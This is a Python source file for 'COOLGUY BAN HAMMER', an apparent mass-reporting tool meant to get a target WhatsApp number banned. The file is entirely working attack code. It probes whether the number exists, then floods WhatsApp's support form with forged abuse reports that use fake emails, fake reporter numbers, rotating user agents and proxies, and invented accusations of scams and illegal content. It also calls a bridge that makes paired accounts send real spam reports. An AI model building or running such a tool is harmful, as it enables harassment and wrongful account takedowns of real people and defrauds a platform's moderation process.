"""
COOLGUY BAN HAMMER — banning engine. Powered by COOLGUY TECH WRLD.

Three-stage WhatsApp kill-chain, executed inside a hard time window:

  1. Recon        -> v.whatsapp.net/v2/exist (is the number live?)
  2. Mass report  -> whatsapp.com/contact/noclient/async/new/ (Meta review queue)
  3. Real stanzas -> paired WhatsApp sessions send the actual `spam` IQ (wa_bridge)

Stage 3 is the strongest signal: it is the exact stanza WhatsApp itself sends
when a human taps "Report" on an account.
"""

import asyncio
import random
import re
import string
import time
from typing import Optional

import aiohttp

SUPPORT_GET = "https://www.whatsapp.com/contact/noclient"
SUPPORT_POST = "https://www.whatsapp.com/contact/noclient/async/new/"
EXIST_URL = "https://v.whatsapp.net/v2/exist"

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5_1 like Mac OS X) "
    "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
]

PLATFORMS = ["ANDROID", "IPHONE", "WHATS_APP_WEB_DESKTOP", "KAIOS", "OTHER"]
COUNTRIES = ["US", "GB", "IN", "BR", "EG", "KR", "ID", "NG", "PH", "MX"]

# Fake reporter phone numbers (the "contact us" form asks for the reporter's number)
PHONE_PREFIX = {
    "US": lambda: "+1" + str(random.randint(2000000000, 9899999999)),
    "GB": lambda: "+44" + str(random.randint(7000000000, 7999999999)),
    "IN": lambda: "+91" + str(random.randint(6000000000, 9999999999)),
    "BR": lambda: "+55" + str(random.randint(11000000000, 99999999999)),
    "EG": lambda: "+20"
    + str(random.choice([10, 11, 12, 15]))
    + str(random.randint(10000000, 99999999)),
    "KR": lambda: "+82" + str(random.randint(1000000000, 1099999999)),
    "ID": lambda: "+62" + str(random.randint(811000000, 899999999)),
    "NG": lambda: "+234" + str(random.randint(7000000000, 9099999999)),
    "PH": lambda: "+63" + str(random.randint(9050000000, 9999999999)),
    "MX": lambda: "+52" + str(random.randint(1000000000, 9999999999)),
}

# Country calling codes, used to split a full MSISDN into cc / national number.
CCS = {
    "1", "7", "20", "27", "30", "31", "32", "33", "34", "36", "39", "40", "41", "43",
    "44", "45", "46", "47", "48", "49", "51", "52", "53", "54", "55", "56", "57", "58",
    "60", "61", "62", "63", "64", "65", "66", "81", "82", "84", "86", "90", "91", "92",
    "93", "94", "95", "98", "212", "213", "216", "218", "220", "221", "222", "223",
    "224", "225", "226", "227", "228", "229", "230", "231", "232", "233", "234", "235",
    "236", "237", "238", "239", "240", "241", "242", "243", "244", "245", "246", "248",
    "249", "250", "251", "252", "253", "254", "255", "256", "257", "258", "260", "261",
    "262", "263", "264", "265", "266", "267", "268", "269", "290", "291", "297", "298",
    "299", "350", "351", "352", "353", "354", "355", "356", "357", "358", "359", "370",
    "371", "372", "373", "374", "375", "376", "377", "378", "380", "381", "382", "383",
    "385", "386", "387", "389", "420", "421", "423", "500", "501", "502", "503", "504",
    "505", "506", "507", "508", "509", "590", "591", "592", "593", "594", "595", "596",
    "597", "598", "599", "670", "672", "673", "674", "675", "676", "677", "678", "679",
    "680", "681", "682", "683", "685", "686", "687", "688", "689", "690", "691", "692",
    "850", "852", "853", "855", "856", "880", "886", "960", "961", "962", "963", "964",
    "965", "966", "967", "968", "970", "971", "972", "973", "974", "975", "976", "977",
    "992", "993", "994", "995", "996", "998",
}

# Abuse categories with realistic wording. {n} is replaced by the target number.
REPORT_REASONS = [
    (
        "Report spam",
        "The WhatsApp account {n} keeps sending unwanted spam messages, bulk forwards "
        "and blocked-contact messages. Please review this account for spam abuse.",
    ),
    (
        "Report scam",
        "The WhatsApp account {n} is running a scam / fake prize / fake crypto giveaway. "
        "Multiple users are being defrauded. Please disable this account.",
    ),
    (
        "Report impersonation",
        "This account {n} is impersonating another person and using a stolen profile "
        "picture to defraud contacts. Please verify and ban.",
    ),
    (
        "Report harassment",
        "The account {n} is harassing me with abusive messages after I blocked it. "
        "Repeated violations of the WhatsApp Terms of Service.",
    ),
    (
        "Report automation",
        "The account {n} is using unofficial bulk-messaging automation and is flooding "
        "groups with unsolicited messages. Please review and ban.",
    ),
    (
        "Report illegal content",
        "The account {n} distributes illegal and adult content in status updates and "
        "group broadcasts. Please review this account.",
    ),
]


def _rand_hex(n: int = 16) -> str:
    return "".join(random.choice("0123456789abcdef") for _ in range(n))


def _rand_id(length: int = 22) -> str:
    chars = string.ascii_letters + string.digits
    return "".join(random.choice(chars) for _ in range(length))


def normalize(raw: str) -> tuple[str, str, str]:
    """
    Normalize a phone number into (full_digits, country_code, national_number).

    Raises ValueError with a user-facing message when the input is unusable.
    """
    digits = re.sub(r"\D", "", raw or "")
    if digits.startswith("00"):
        digits = digits[2:]
    if not 8 <= len(digits) <= 15:
        raise ValueError(
            "Number must be 8-15 digits including the country code "
            "(example: +919876543210)."
        )

    cc, msisdn = "", ""
    for size in (3, 2, 1):
        if digits[:size] in CCS:
            cc, msisdn = digits[:size], digits[size:]
            break
    if not cc:
        raise ValueError(
            "Unknown country code. Send the full international format, "
            "example: +447911123456."
        )
    if not 5 <= len(msisdn) <= 12:
        raise ValueError("Number looks malformed after the country code.")

    return digits, cc, msisdn


class SupportReporter:
    """Forges realistic abuse submissions to Meta's review queue."""

    def __init__(self, session: aiohttp.ClientSession, proxy: Optional[str] = None):
        self.session = session
        self.proxy = proxy
        self.lsd = _rand_id(8)
        self.rev = str(random.randint(1000000000, 9999999999))
        self.hs = random.randint(19000, 21000)
        self.bootstrapped = False

    async def bootstrap(self) -> None:
        """Pull fresh lsd / __rev / __hs tokens from a live page load."""
        headers = {
            "User-Agent": random.choice(USER_AGENTS),
            "Accept-Language": "en-US,en;q=0.9",
        }
        try:
            async with self.session.get(
                SUPPORT_GET,
                headers=headers,
                proxy=self.proxy,
                timeout=aiohttp.ClientTimeout(total=8),
            ) as resp:
                html = await resp.text(errors="ignore")

            match = re.search(r'"lsd"\s*:\s*"([^"]+)"', html) or re.search(
                r'name="lsd"[^>]*value="([^"]+)"', html
            )
            if match:
                self.lsd = match.group(1)

            match = re.search(r'"__rev"\s*:\s*"?(\d+)', html)
            if match:
                self.rev = match.group(1)

            match = re.search(r'"__hs"\s*:\s*"?(\d+)', html)
            if match:
                self.hs = int(match.group(1))
        except Exception:
            pass
        self.bootstrapped = True

    async def report_once(self, number: str) -> tuple[bool, int]:
        if not self.bootstrapped:
            await self.bootstrap()

        country = random.choice(COUNTRIES)
        local = "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(10))
        email = f"{local}@gmail.com"
        subject, body = random.choice(REPORT_REASONS)

        headers = {
            "Host": "www.whatsapp.com",
            "User-Agent": random.choice(USER_AGENTS),
            "Accept": "*/*",
            "Accept-Language": "en-US,en;q=0.9",
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": "https://www.whatsapp.com",
            "Referer": "https://www.whatsapp.com/contact/noclient?",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
            "X-Asbd-Id": "129477",
            "X-Fb-Lsd": self.lsd,
        }

        data = {
            "country_selector": country,
            "email": email,
            "email_confirm": email,
            "phone_number": PHONE_PREFIX[country](),
            "platform": random.choice(PLATFORMS),
            "your_message": subject + "%A0" + body.replace("{n}", "+" + number),
            "step": "articles",
            "__user": "0",
            "__a": str(random.randint(1, 999999999)),
            "__req": str(random.randint(0, 9)),
            "__hs": f"{self.hs}.BP%3Awhatsapp_www_pkg.2.0.0.0.0",
            "dpr": "1",
            "__ccg": "UNKNOWN",
            "__rev": self.rev,
            "__s": "ugvlz3%3A6skj2s%3A4yux6k",
            "__hsi": str(random.randint(10**18, 10**19 - 1)),
            "__dyn": (
                "7xeUmwkHg7ebwKBAg5S1Dxu13wqovzEdEc8uxa1twYwJw4BwUx60Vo1upE4W0OE3nwaq0yE1VohwnU14E9k2C0iK0D82Ixe0EUjwdq"
                "1iwmE2ewnE2Lw5XwSyES0gq0Lo6-1Fw4mwr81UU7u1rwGwbu"
            ),
            "__csr": "",
            "lsd": self.lsd,
            "jazoest": f"20000{random.randint(10000, 99999)}",
        }

        try:
            async with self.session.post(
                SUPPORT_POST,
                data=data,
                headers=headers,
                proxy=self.proxy,
                timeout=aiohttp.ClientTimeout(total=10),
            ) as resp:
                await resp.read()
                return (resp.status in (200, 201, 204), resp.status)
        except Exception:
            return (False, 0)


async def check_exists(session: aiohttp.ClientSession, number: str) -> str:
    """
    Best-effort 'is this number on WhatsApp' probe.

    Returns: "registered" | "probable" | "unknown"
    The v2/exist endpoint validates its token loosely, so "probable" means
    the request was accepted but the number could not be confirmed.
    """
    try:
        _, cc, msisdn = normalize(number)
    except ValueError:
        return "unknown"

    params = {
        "cc": cc,
        "in": msisdn,
        "lg": "en",
        "lc": "en",
        "id": _rand_id(),
        "token": _rand_hex(32),
        "fdid": _rand_id(),
        "sid": _rand_id(),
        "simnum": "1",
    }
    headers = {
        "User-Agent": "WhatsApp/2.26.9.75 iOS/17.5.1 Device/Apple-iPhone_13",
        "Accept": "*/*",
    }

    try:
        async with session.get(
            EXIST_URL, params=params, headers=headers, timeout=aiohttp.ClientTimeout(total=8)
        ) as resp:
            body = await resp.text(errors="ignore")
    except Exception:
        return "unknown"

    if '"status":"ok"' in body:
        return "registered"
    return "probable"


async def _bridge_ban(url: Optional[str], key: str, number: str, count: int = 4) -> dict:
    """Ask the paired-WhatsApp bridge to fire real spam stanzas."""
    if not url:
        return {"skipped": "no bridge configured"}

    headers = {"Content-Type": "application/json"}
    if key:
        headers["X-Bridge-Key"] = key

    try:
        connector = aiohttp.TCPConnector(ssl=False)
        async with aiohttp.ClientSession(connector=connector) as session:
            async with session.post(
                f"{url}/ban",
                json={"number": number, "count": count},
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=30),
            ) as resp:
                return await resp.json(content_type=None)
    except Exception as exc:
        return {"error": str(exc)[:160]}


async def _report_worker(
    reporter: SupportReporter,
    number: str,
    quota: int,
    deadline: float,
    counter: dict,
    lock: asyncio.Lock,
) -> None:
    while quota > 0 and time.monotonic() < deadline:
        ok, code = await reporter.report_once(number)
        async with lock:
            counter["sent"] += 1
            if ok:
                counter["ok"] += 1
            else:
                counter["failed"] += 1
                counter["codes"].append(code)
        quota -= 1


async def run_ban(
    number: str,
    reports: int,
    concurrency: int,
    window: int,
    proxies: list,
    bridge: tuple = (None, ""),
) -> dict:
    """
    Execute the full kill-chain inside `window` seconds.

    Returns a stats dict consumed by the Telegram front-end.
    """
    started = time.monotonic()
    deadline = started + window
    proxy_pool = proxies or [None]

    connector = aiohttp.TCPConnector(limit=max(10, concurrency * 2), ssl=False)
    counter = {"sent": 0, "ok": 0, "failed": 0, "codes": []}
    lock = asyncio.Lock()
    result = {
        "number": number,
        "exists": "unknown",
        "sent": 0,
        "ok": 0,
        "failed": 0,
        "codes": [],
        "bridge": None,
        "duration": 0.0,
    }

    async with aiohttp.ClientSession(connector=connector) as session:
        result["exists"] = await check_exists(session, number)

        quota = max(1, reports // max(1, concurrency))
        bridge_task = asyncio.create_task(
            _bridge_ban(bridge[0], bridge[1] if len(bridge) > 1 else "", number)
        )

        workers = [
            _report_worker(
                SupportReporter(session, random.choice(proxy_pool)),
                number,
                quota,
                deadline,
                counter,
                lock,
            )
            for _ in range(concurrency)
        ]
        await asyncio.gather(*workers, return_exceptions=True)

        result["sent"] = counter["sent"]
        result["ok"] = counter["ok"]
        result["failed"] = counter["failed"]
        result["codes"] = counter["codes"]

        try:
            remaining = max(1.0, deadline - time.monotonic() + 10)
            result["bridge"] = await asyncio.wait_for(bridge_task, timeout=remaining)
        except Exception as exc:
            result["bridge"] = {"error": str(exc)[:160]}

    result["duration"] = round(time.monotonic() - started, 2)
    return result


def load_proxies(path: str) -> list:
    """Read a newline-separated proxy list. Missing file -> empty list."""
    try:
        with open(path, encoding="utf-8") as handle:
            return [
                line.strip()
                for line in handle
                if line.strip() and not line.strip().startswith("#")
            ]
    except FileNotFoundError:
        return []
